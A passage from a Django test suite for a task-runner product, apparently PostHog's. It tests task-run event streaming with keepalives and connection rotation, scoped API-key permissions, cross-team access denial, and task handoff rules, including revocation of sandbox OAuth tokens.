            response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([event["event"] for event in events], [None, "stream-end"])
        self.assertEqual(events[0]["data"]["type"], "task_run_state")
        self.assertEqual(events[0]["data"]["status"], TaskRun.Status.COMPLETED)
        self.assertEqual(events[1]["data"], {"status": "complete"})

    @override_settings(TASK_RUN_STREAM_PRESENCE_GATED_ORIGINS=["user_created"])
    def test_stream_presence_gated_run_reads_missing_stream_instead_of_erroring(self):
        task = self.create_task()
        run = task.create_run()
        self.assertIs(run.state["stream_presence_gated"], True)

        captured: dict = {}

        async def fake_read(
            redis_stream: TaskRunRedisStream, start_id: str = "0", **kwargs
        ) -> AsyncGenerator[TaskRunStreamEntryOrKeepalive]:
            captured["start_id"] = start_id
            yield (
                "1-1",
                {
                    "type": "notification",
                    "notification": {"jsonrpc": "2.0", "method": "_posthog/console", "params": {}},
                },
            )

        with (
            patch.object(TaskRunRedisStream, "read_stream_entries", fake_read),
            patch.object(TaskRunRedisStream, "get_latest_stream_id", AsyncMock(return_value="5-5")) as mock_latest,
            patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_WAIT_TIMEOUT_SECONDS", 0.2),
        ):
            response = self.client.get(self._stream_url(task, run) + "?start=latest")
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([event for event in events if event["event"] == "error"], [])
        self.assertEqual(captured["start_id"], "0")
        mock_latest.assert_not_awaited()

        async def _watched() -> bool:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            watched_key = get_task_run_stream_watched_key(get_task_run_stream_key(str(run.id)))
            return bool(await redis_stream._redis_client.exists(watched_key))

        self.assertTrue(asyncio.run(_watched()))


class TestTaskRunRedisStreamKeepalive(SimpleTestCase):
    def test_read_stream_entries_yields_keepalive_sentinel_when_idle(self):
        class StubRedis:
            def __init__(self):
                self.calls = 0

            async def xread(self, *_args, **_kwargs):
                self.calls += 1
                if self.calls == 1:
                    return []
                return [
                    [
                        b"task-run-stream:test",
                        [
                            (
                                b"1-0",
                                {b"data": json.dumps({"type": "STREAM_STATUS", "status": "complete"}).encode("utf-8")},
                            )
                        ],
                    ]
                ]

        async def collect_items() -> list[object]:
            redis_stream = TaskRunRedisStream("task-run-stream:test")
            redis_stream._redis_client = StubRedis()
            items: list[object] = []
            # Force the idle branch immediately so the test does not wait on wall-clock time.
            async for item in redis_stream.read_stream_entries(keepalive_interval_seconds=0):
                items.append(item)
            return items

        self.assertEqual(asyncio.run(collect_items()), [None])


class TestTaskRunStreamKeepaliveAPI(BaseTaskAPITest):
    def _stream_url(self, task: Task, run: TaskRun) -> str:
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream/"

    def test_stream_emits_keepalive_while_waiting_for_stream_creation(self):
        task = self.create_task()
        run = task.create_run()

        async def fake_read_stream_entries(self, *args, **kwargs):
            yield (
                "1-0",
                {
                    "type": "notification",
                    "timestamp": "2026-01-01T00:00:01Z",
                    "notification": {
                        "jsonrpc": "2.0",
                        "method": "_posthog/console",
                        "params": {
                            "sessionId": str(run.id),
                            "level": "info",
                            "message": "after stream creation",
                        },
                    },
                },
            )

        with (
            patch.object(TaskRunRedisStream, "exists", new=AsyncMock(side_effect=[False, True])),
            patch.object(TaskRunRedisStream, "read_stream_entries", new=fake_read_stream_entries),
            patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_KEEPALIVE_INTERVAL_SECONDS", 0),
        ):
            response = cast(
                StreamingHttpResponse,
                self.client.get(self._stream_url(task, run), HTTP_ACCEPT="text/event-stream"),
            )
            content = b"".join(cast(Iterator[bytes], response.streaming_content)).decode("utf-8")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("event: keepalive", content)
        self.assertIn("after stream creation", content)
        self.assertLess(content.index("event: keepalive"), content.index("after stream creation"))

    def test_stream_emits_keepalive_comments_while_idle(self):
        task = self.create_task()
        run = task.create_run()

        async def fake_read_stream_entries(self, *args, **kwargs):
            yield None
            yield (
                "1-0",
                {
                    "type": "notification",
                    "timestamp": "2026-01-01T00:00:01Z",
                    "notification": {
                        "jsonrpc": "2.0",
                        "method": "_posthog/console",
                        "params": {
                            "sessionId": str(run.id),
                            "level": "info",
                            "message": "after idle gap",
                        },
                    },
                },
            )

        with (
            patch.object(TaskRunRedisStream, "wait_for_stream", new=AsyncMock(return_value=True)),
            patch.object(TaskRunRedisStream, "read_stream_entries", new=fake_read_stream_entries),
        ):
            response = cast(
                StreamingHttpResponse,
                self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"}),
            )
            content = b"".join(cast(Iterator[bytes], response.streaming_content)).decode("utf-8")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("event: keepalive", content)
        self.assertIn('"type": "keepalive"', content)
        self.assertIn("after idle gap", content)


class TestTaskRunStreamConnectionCapAPI(BaseTaskAPITest):
    def _stream_url(self, task: Task, run: TaskRun) -> str:
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream/"

    def _mark_stream_complete(self, run: TaskRun) -> None:
        async def _mark() -> None:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            await redis_stream.mark_complete()

        asyncio.run(_mark())

    def _read_stream_ids(self, run: TaskRun) -> list[str]:
        async def _read() -> list[str]:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            messages = await redis_stream._redis_client.xrange(get_task_run_stream_key(str(run.id)))
            return [msg_id.decode("utf-8") if isinstance(msg_id, bytes) else msg_id for msg_id, _ in messages]

        return asyncio.run(_read())

    def _collect_sse_events(self, response: StreamingHttpResponse) -> list[dict]:
        content = b"".join(cast(Iterator[bytes], response.streaming_content)).decode("utf-8")
        events: list[dict] = []
        for block in [part.strip() for part in content.split("\n\n") if part.strip()]:
            event_name = None
            event_id = None
            data = None
            for line in block.splitlines():
                if line.startswith("event: "):
                    event_name = line[7:]
                elif line.startswith("id: "):
                    event_id = line[4:]
                elif line.startswith("data: "):
                    data = json.loads(line[6:])
            events.append({"event": event_name, "id": event_id, "data": data})
        return events

    @parameterized.expand(
        [
            ("after_real_event", False, "before cap"),
            ("on_keepalive_only_iteration", True, "event: keepalive"),
        ]
    )
    def test_stream_rotates_cleanly_when_connection_cap_elapses(
        self, _name: str, idle_first: bool, expected_marker: str
    ) -> None:
        task = self.create_task()
        run = task.create_run()

        def _console_event(message: str) -> dict:
            return {
                "type": "notification",
                "timestamp": "2026-01-01T00:00:01Z",
                "notification": {
                    "jsonrpc": "2.0",
                    "method": "_posthog/console",
                    "params": {"sessionId": str(run.id), "level": "info", "message": message},
                },
            }

        async def fake_read_stream_entries(
            self: TaskRunRedisStream, *args: Any, **kwargs: Any
        ) -> AsyncGenerator[TaskRunStreamEntryOrKeepalive]:
            if idle_first:
                yield None
            else:
                yield ("1-0", _console_event("before cap"))
            yield ("2-0", _console_event("after cap"))

        observe_closed = MagicMock()
        with (
            patch.object(TaskRunRedisStream, "read_stream_entries", new=fake_read_stream_entries),
            # A cap of 0 trips the elapsed check on the first yield, so the test
            # exercises the rotation path without sleeping through real time. The
            # keepalive case proves the check runs on idle yields too: if it only
            # ran after real events, an idle stream would never rotate.
            patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_CONNECTION_MAX_SECONDS", 0),
            patch("products.tasks.backend.presentation.views.api.observe_stream_connection_closed", observe_closed),
        ):
            response = cast(
                StreamingHttpResponse,
                self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"}),
            )
            content = b"".join(cast(Iterator[bytes], response.streaming_content)).decode("utf-8")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        # Whatever was already delivered is kept; the stream then signals rotation
        # (so clients can tell it apart from run completion) and ends without an
        # error event, letting the client resume from its Last-Event-ID cursor.
        self.assertIn(expected_marker, content)
        self.assertNotIn("after cap", content)
        self.assertNotIn("event: error", content)
        self.assertTrue(content.endswith('event: end\ndata: {"type": "rotated"}\n\n'))
        observe_closed.assert_called_once()
        self.assertEqual(observe_closed.call_args.args[1], "rotated")

    def test_stream_resumes_after_rotation_without_gap_or_duplicate(self) -> None:
        task = self.create_task()
        run = task.create_run()
        run.emit_console_event("info", "first message")
        run.emit_console_event("info", "second message")
        stream_ids = self._read_stream_ids(run)

        # A cap of 0 rotates the first connection after its first yield, leaving
        # the two console events for the resumed connection to pick up.
        with patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_CONNECTION_MAX_SECONDS", 0):
            first_response = cast(
                StreamingHttpResponse,
                self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"}),
            )
            first_events = self._collect_sse_events(first_response)

        self.assertEqual(first_response.status_code, status.HTTP_200_OK)
        # The rotation marker is the last thing on the wire and carries no id, so
        # it can't poison the client's resume cursor.
        self.assertEqual(first_events[-1], {"event": "end", "id": None, "data": {"type": "rotated"}})
        first_data_events = first_events[:-1]
        self.assertEqual([event["id"] for event in first_data_events], [stream_ids[0]])
        # stream_ids[0] is the task_run_state event create_run publishes — the
        # console events are deliberately left for the resumed connection.
        self.assertEqual(first_data_events[0]["data"]["type"], "task_run_state")

        self._mark_stream_complete(run)

        second_response = cast(
            StreamingHttpResponse,
            self.client.get(
                self._stream_url(task, run),
                headers={"accept": "text/event-stream", "last-event-id": first_data_events[0]["id"]},
            ),
        )

        self.assertEqual(second_response.status_code, status.HTTP_200_OK)
        second_events = self._collect_sse_events(second_response)
        # The run was marked complete, so the resumed connection ends with the in-band
        # completion sentinel (id-less, so it can't poison the resume cursor) rather than
        # a bare EOF or a rotation marker.
        self.assertEqual(second_events[-1]["event"], "stream-end")
        second_data_events = [event for event in second_events if event["event"] != "stream-end"]
        # Resuming from the rotated connection's last id delivers the remaining
        # events exactly once — no gap, no duplicate.
        self.assertEqual([event["id"] for event in second_data_events], stream_ids[1:])
        self.assertEqual(
            [event["data"]["notification"]["params"]["message"] for event in second_data_events],
            ["first message", "second message"],
        )


class TestTasksAPIPermissions(BaseTaskAPITest):
    def setUp(self):
        super().setUp()
        # Create another team/org for cross-team tests
        self.other_org = Organization.objects.create(name="Other Org")
        self.other_team = Team.objects.create(organization=self.other_org, name="Other Team")
        self.other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        self.other_org.members.add(self.other_user)
        OrganizationMembership.objects.filter(user=self.other_user, organization=self.other_org).update(
            level=OrganizationMembership.Level.ADMIN
        )

    def test_authentication_required(self):
        task = self.create_task()

        self.client.force_authenticate(None)

        endpoints = [
            ("/api/projects/@current/tasks/", "GET"),
            (f"/api/projects/@current/tasks/{task.id}/", "GET"),
        ]

        for url, method in endpoints:
            response = getattr(self.client, method.lower())(url)
            self.assertEqual(response.status_code, status.HTTP_401_UNAUTHORIZED, f"Failed for {method} {url}")

    def test_cross_team_task_access_forbidden(self):
        # Create task in other team
        other_task = Task.objects.create(
            team=self.other_team,
            title="Other Team Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )

        # Try to access other team's task
        response = self.client.get(f"/api/projects/@current/tasks/{other_task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

        # Try to update other team's task
        response = self.client.patch(
            f"/api/projects/@current/tasks/{other_task.id}/", {"title": "Hacked Title"}, format="json"
        )
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

        # Try to delete other team's task
        response = self.client.delete(f"/api/projects/@current/tasks/{other_task.id}/")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_list_endpoints_only_return_team_resources(self):
        # Create resources in both teams

        my_task = self.create_task("My Task")

        other_task = Task.objects.create(
            team=self.other_team,
            title="Other Task",
            description="Description",
            origin_product=Task.OriginProduct.USER_CREATED,
        )

        # List tasks should only return my team's tasks
        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task_ids = [t["id"] for t in response.json()["results"]]
        self.assertIn(str(my_task.id), task_ids)
        self.assertNotIn(str(other_task.id), task_ids)

    @parameterized.expand(
        [
            ("task:read", "GET", "/api/projects/@current/tasks/", True),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/", True),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/usage/", True),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/", True),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/", True),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/connection_token/", False),
            ("task:read", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/", True),
            (
                "task:read",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/",
                True,
            ),
            (
                "task:read",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/versions/1/",
                True,
            ),
            (
                "other_scope:read",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/versions/1/",
                False,
            ),
            (
                "task:read",
                "POST",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/",
                False,
            ),
            (
                "task:read",
                "POST",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/edit/",
                False,
            ),
            ("task:read", "POST", "/api/projects/@current/tasks/", False),
            ("task:read", "PATCH", f"/api/projects/@current/tasks/{{task_id}}/", False),
            ("task:read", "DELETE", f"/api/projects/@current/tasks/{{task_id}}/", False),
            ("task:read", "POST", f"/api/projects/@current/tasks/{{task_id}}/run/", False),
            ("task:write", "GET", "/api/projects/@current/tasks/", True),
            ("task:write", "POST", "/api/projects/@current/tasks/", True),
            ("task:write", "PATCH", f"/api/projects/@current/tasks/{{task_id}}/", True),
            ("task:write", "DELETE", f"/api/projects/@current/tasks/{{task_id}}/", True),
            ("task:write", "POST", f"/api/projects/@current/tasks/{{task_id}}/run/", True),
            ("task:write", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/", True),
            ("task:write", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/", True),
            ("task:write", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/connection_token/", True),
            ("task:write", "POST", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/start/", True),
            (
                "task:write",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/",
                True,
            ),
            (
                "task:write",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/",
                True,
            ),
            (
                "task:write",
                "POST",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/",
                True,
            ),
            (
                "task:write",
                "POST",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/edit/",
                True,
            ),
            ("other_scope:read", "GET", "/api/projects/@current/tasks/", False),
            ("other_scope:write", "POST", "/api/projects/@current/tasks/", False),
            ("*", "GET", "/api/projects/@current/tasks/", True),
            ("*", "POST", "/api/projects/@current/tasks/", True),
            ("*", "POST", f"/api/projects/@current/tasks/{{task_id}}/run/", True),
            ("*", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/", True),
            ("*", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/", True),
            ("*", "POST", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/start/", True),
            ("*", "GET", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/", True),
            (
                "*",
                "GET",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/",
                True,
            ),
            ("*", "POST", f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/", True),
            (
                "*",
                "POST",
                f"/api/projects/@current/tasks/{{task_id}}/runs/{{run_id}}/living_artifacts/{{artifact_id}}/edit/",
                True,
            ),
        ]
    )
    def test_scoped_api_key_permissions(self, scope, method, url_template, should_have_access):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)

        api_key_value = generate_random_token_personal()

        PersonalAPIKey.objects.create(
            user=self.user,
            label=f"Test API Key - {scope}",
            secure_value=hash_key_value(api_key_value),
            scopes=[scope],
        )

        url = url_template.format(
            task_id=task.id,
            run_id=run.id,
            artifact_id=uuid.uuid4(),
        )

        self.client.force_authenticate(None)

        data = {}
        if method == "POST" and url == "/api/projects/@current/tasks/":
            data = {
                "title": "New Task",
                "description": "Description",
                "origin_product": Task.OriginProduct.USER_CREATED,
            }
        elif method == "PATCH" and "/tasks/" in url:
            data = {"title": "Updated Task"}
        elif method == "POST" and "/living_artifacts/" in url and url.endswith("/edit/"):
            data = {"content": "# Updated report"}

        if method == "GET":
            response = self.client.get(url, headers={"authorization": f"Bearer {api_key_value}"})
        elif method == "POST":
            response = self.client.post(url, data, format="json", headers={"authorization": f"Bearer {api_key_value}"})
        elif method == "PATCH":
            response = self.client.patch(url, data, format="json", headers={"authorization": f"Bearer {api_key_value}"})
        elif method == "DELETE":
            response = self.client.delete(url, headers={"authorization": f"Bearer {api_key_value}"})
        else:
            self.fail(f"Unsupported method: {method}")

        if should_have_access:
            self.assertNotEqual(
                response.status_code,
                status.HTTP_403_FORBIDDEN,
                f"Expected access but got 403 for {scope} on {method} {url}",
            )
        else:
            self.assertEqual(
                response.status_code,
                status.HTTP_403_FORBIDDEN,
                f"Expected 403 but got {response.status_code} for {scope} on {method} {url}",
            )


class TestTaskHandoffAPI(BaseTaskAPITest):
    def _handoff_url(self, task: Task) -> str:
        return f"/api/projects/@current/tasks/{task.id}/handoff/"

    def test_handoff_transfers_ownership_and_posts_thread_announcement(self):
        recipient = self.create_organization_user("recipient")
        integration = _grant_user_github_access(self.user)
        task = self.create_task(created_by=self.user)
        task.github_user_integration = integration
        task.save()
        conversation = Conversation.objects.create(
            user=self.user,
            team=self.team,
            agent_runtime=Conversation.AgentRuntime.SANDBOX,
            task=task,
            sandbox_task_id=task.id,
            sandbox_run_id=uuid.uuid4(),
        )

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["created_by"]["id"], recipient.id)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, recipient.id)
        self.assertIsNone(task.github_user_integration_id)
        self.assertIsInstance((task.state or {}).get(TASK_OWNERSHIP_VERSION_STATE_KEY), str)
        conversation.refresh_from_db()
        self.assertIsNone(conversation.task_id)
        self.assertIsNone(conversation.sandbox_task_id)
        self.assertIsNone(conversation.sandbox_run_id)
        with team_scope(self.team.id):
            announcement = task.thread_messages.get(event="task_handed_off")
        self.assertEqual(announcement.author_kind, "system")
        self.assertEqual(announcement.author_id, self.user.id)
        self.assertEqual(
            announcement.payload,
            {
                "from_user_id": self.user.id,
                "to_user_id": recipient.id,
                "from_display_name": "Test",
                "to_display_name": "Other",
            },
        )

    # A claim left with the previous owner would refuse every rerun the new owner starts, but a replacement task the
    # previous owner still runs under the same claim keeps it.
    @parameterized.expand([("only_task_on_claim", False, "recipient"), ("replacement_shares_claim", True, "owner")])
    def test_handoff_moves_the_report_claim_the_task_works_under(
        self, _name: str, with_replacement: bool, expected_holder: str
    ) -> None:
        from products.signals.backend.facade.report_tasks import record_report_task
        from products.signals.backend.models import SignalReport

        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        report = SignalReport.objects.create(team=self.team, status=SignalReport.Status.READY)
        record_report_task(team_id=self.team.id, report_id=str(report.id), task_id=str(task.id))
        if with_replacement:
            replacement = self.create_task(title="Replacement", created_by=self.user)
            record_report_task(team_id=self.team.id, report_id=str(report.id), task_id=str(replacement.id))

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        assignee = self.client.get(f"/api/projects/{self.team.id}/signals/reports/{report.id}/").json()["assignee"]
        holder = recipient if expected_holder == "recipient" else self.user
        self.assertEqual((assignee["kind"], assignee["user"]["id"]), ("user", holder.id))

    def test_handoff_claim_follows_the_owner_when_a_second_handoff_commits_first(self) -> None:
        from products.signals.backend.facade.report_tasks import record_report_task
        from products.signals.backend.models import SignalReport

        recipient = self.create_organization_user("recipient")
        third = self.create_organization_user("third")
        task = self.create_task(created_by=self.user)
        report = SignalReport.objects.create(team=self.team, status=SignalReport.Status.READY)
        record_report_task(team_id=self.team.id, report_id=str(report.id), task_id=str(task.id))

        with self.captureOnCommitCallbacks() as first_handoff_callbacks:
            self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")
        recipient_client = APIClient()
        recipient_client.force_authenticate(recipient)
        with self.captureOnCommitCallbacks(execute=True):
            response = recipient_client.post(self._handoff_url(task), {"user": third.id}, format="json")
        for callback in first_handoff_callbacks:
            callback()

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        assignee = self.client.get(f"/api/projects/{self.team.id}/signals/reports/{report.id}/").json()["assignee"]
        self.assertEqual(assignee["user"]["id"], third.id)

    @parameterized.expand(
        [
            ("active_run", False, "Finish or cancel active runs before handing off this task."),
            ("scout_trial", True, "Scout comparison tasks stay with the operator who launched them."),
        ]
    )
    def test_handoff_rejects_restricted_tasks(self, _name: str, is_trial: bool, message: str) -> None:
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        if is_trial:
            task.origin_product = Task.OriginProduct.SIGNALS_SCOUT
            task.origin_key = f"scout-trial:{uuid.uuid4()}"
            task.save(update_fields=["origin_product", "origin_key"])
        TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.COMPLETED if is_trial else TaskRun.Status.QUEUED
        )

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(
            response.json(),
            {
                "type": "validation_error",
                "code": "invalid_input",
                "detail": message,
                "attr": "user",
            },
        )
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_keeps_previous_owner_runs_read_only(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        recipient_client = APIClient()
        recipient_client.force_authenticate(recipient)
        run_url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/"
        self.assertEqual(recipient_client.get(run_url).status_code, status.HTTP_200_OK)
        self.assertEqual(recipient_client.get(f"{run_url}compute_usage/").status_code, status.HTTP_200_OK)
        self.assertEqual(
            recipient_client.patch(run_url, {"stage": "build"}, format="json").status_code,
            status.HTTP_404_NOT_FOUND,
        )
        self.assertEqual(
            recipient_client.post(
                f"{run_url}living_artifacts/",
                {"name": "old-run.md", "artifact_type": "document", "content": "old"},
                format="json",
            ).status_code,
            status.HTTP_404_NOT_FOUND,
        )

    def test_handoff_rejects_open_sandbox_session(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)
        now = django_timezone.now()
        SandboxSession.objects.unscoped().create(
            team=self.team,
            task_run=run,
            sandbox_id="sandbox-still-closing",
            cpu_cores=1,
            memory_gb=1,
            ttl_seconds=3600,
            created_at=now,
            ttl_expires_at=now + timedelta(hours=1),
        )

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(
            response.json()["detail"],
            "Wait for active sandboxes to shut down before handing off this task.",
        )
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_revokes_task_bound_sandbox_oauth_tokens(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        self._sandbox_oauth_client(task.id)
        access_token = OAuthAccessToken.objects.get(sandbox_task_id=task.id)

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertFalse(OAuthAccessToken.objects.filter(id=access_token.id).exists())

    def test_handoff_rejects_built_in_agent_oauth(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        application = OAuthApplication.objects.create(
            name="Built-in agent sandbox",
            client_type=OAuthApplication.CLIENT_CONFIDENTIAL,
            authorization_grant_type=OAuthApplication.GRANT_AUTHORIZATION_CODE,
            redirect_uris="https://example.com/callback",
            algorithm="RS256",
            organization=self.organization,
            user=self.user,
        )
        access_token = OAuthAccessToken.objects.create(
            user=self.user,
            application=application,
            token=f"pha_task_agent_{uuid.uuid4().hex}",
            expires=django_timezone.now() + timedelta(hours=1),
            scope=f"task:read task:write {MCP_BUILT_IN_AGENT_SCOPE}",
            scoped_teams=[self.team.id],
        )
        client = APIClient()
        client.credentials(HTTP_AUTHORIZATION=f"Bearer {access_token.token}")

        response = client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_rejects_unbound_legacy_sandbox_oauth(self):
        recipient = self.create_organization_user("recipient")
        task = self.create_task(created_by=self.user)
        client = self._sandbox_oauth_client(task.id, bound=False, internal_scope=True)

        response = client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_rejects_task_bound_sandbox_agent_from_another_task(self):
        recipient = self.create_organization_user("recipient")
        bound_task = self.create_task(created_by=self.user)
        task = self.create_task(created_by=self.user)
        client = self._sandbox_oauth_client(bound_task.id)

        response = client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        task.refresh_from_db()
        self.assertEqual(task.created_by_id, self.user.id)

    def test_handoff_moves_private_space_task_into_recipient_space(self):
        recipient = self.create_organization_user("recipient")
        with team_scope(self.team.id):
            personal = Channel.objects.create(
                team=self.team, name="me", channel_type=Channel.ChannelType.PERSONAL, created_by=self.user
            )
        task = self.create_task(created_by=self.user)
        task.channel = personal
        task.save()

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        with team_scope(self.team.id):
            self.assertIsNotNone(task.channel)
            self.assertEqual(task.channel.channel_type, Channel.ChannelType.PERSONAL)
            self.assertEqual(task.channel.created_by_id, recipient.id)
        # The previous owner loses sight of a private-space task; the recipient can see and drive it.
        self.assertEqual(
            self.client.get(f"/api/projects/@current/tasks/{task.id}/").status_code, status.HTTP_404_NOT_FOUND
        )
        recipient_client = APIClient()
        recipient_client.force_authenticate(recipient)
        self.assertEqual(
            recipient_client.get(f"/api/projects/@current/tasks/{task.id}/").status_code, status.HTTP_200_OK
        )
        self.assertEqual(
            recipient_client.patch(
                f"/api/projects/@current/tasks/{task.id}/", {"title": "Taken over"}, format="json"
            ).status_code,
            status.HTTP_200_OK,
        )
        self.assertEqual(
            self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/", {"title": "Still mine"}, format="json"
            ).status_code,
            status.HTTP_404_NOT_FOUND,
        )

    def test_handoff_keeps_task_in_shared_space(self):
        recipient = self.create_organization_user("recipient")
        with team_scope(self.team.id):
            shared = Channel.objects.create(team=self.team, name="general", created_by=self.user)
        task = self.create_task(created_by=self.user)
        task.channel = shared
        task.save()

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.channel_id, shared.id)
        recipient_client = APIClient()
        recipient_client.force_authenticate(recipient)
        for client in (self.client, recipient_client):
            self.assertEqual(client.get(f"/api/projects/@current/tasks/{task.id}/").status_code, status.HTTP_200_OK)

    def test_handoff_adds_recipient_to_a_private_space(self):
        recipient = self.create_organization_user("recipient")
        private = tasks_facade.create_private_channel(
            self.team.id, self.user.id, name="squad", member_ids=[], star=False
        )
        assert private is not None
        with team_scope(self.team.id):
            channel = Channel.objects.get(id=private.id)
        task = self.create_task(created_by=self.user)
        task.channel = channel
        task.save()

        response = self.client.post(self._handoff_url(task), {"user": recipient.id}, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.channel_id, channel.id)
        self.assertTrue(
            ChannelMembership.objects.unscoped().filter(channel_id=channel.id, user_id=recipient.id).exists()
        )

        recipient_client = APIClient()
        recipient_client.force_authenticate(recipient)
        for client in (self.client, recipient_client):
            self.assertEqual(client.get(f"/api/projects/@current/tasks/{task.id}/").status_code, status.HTTP_200_OK)

    def test_handoff_requires_control_of_the_task(self):
        colleague = self.create_organization_user("colleague")
        with team_scope(self.team.id):
            shared = Channel.objects.create(team=self.team, name="general", created_by=self.user)
        task = self.create_task(created_by=self.user)
        task.channel = shared
        task.save()
        colleague_client = APIClient()
        colleague_client.force_authenticate(colleague)

        response = colleague_client.post(self._handoff_url(task), {"user": colleague.id}, format="json")

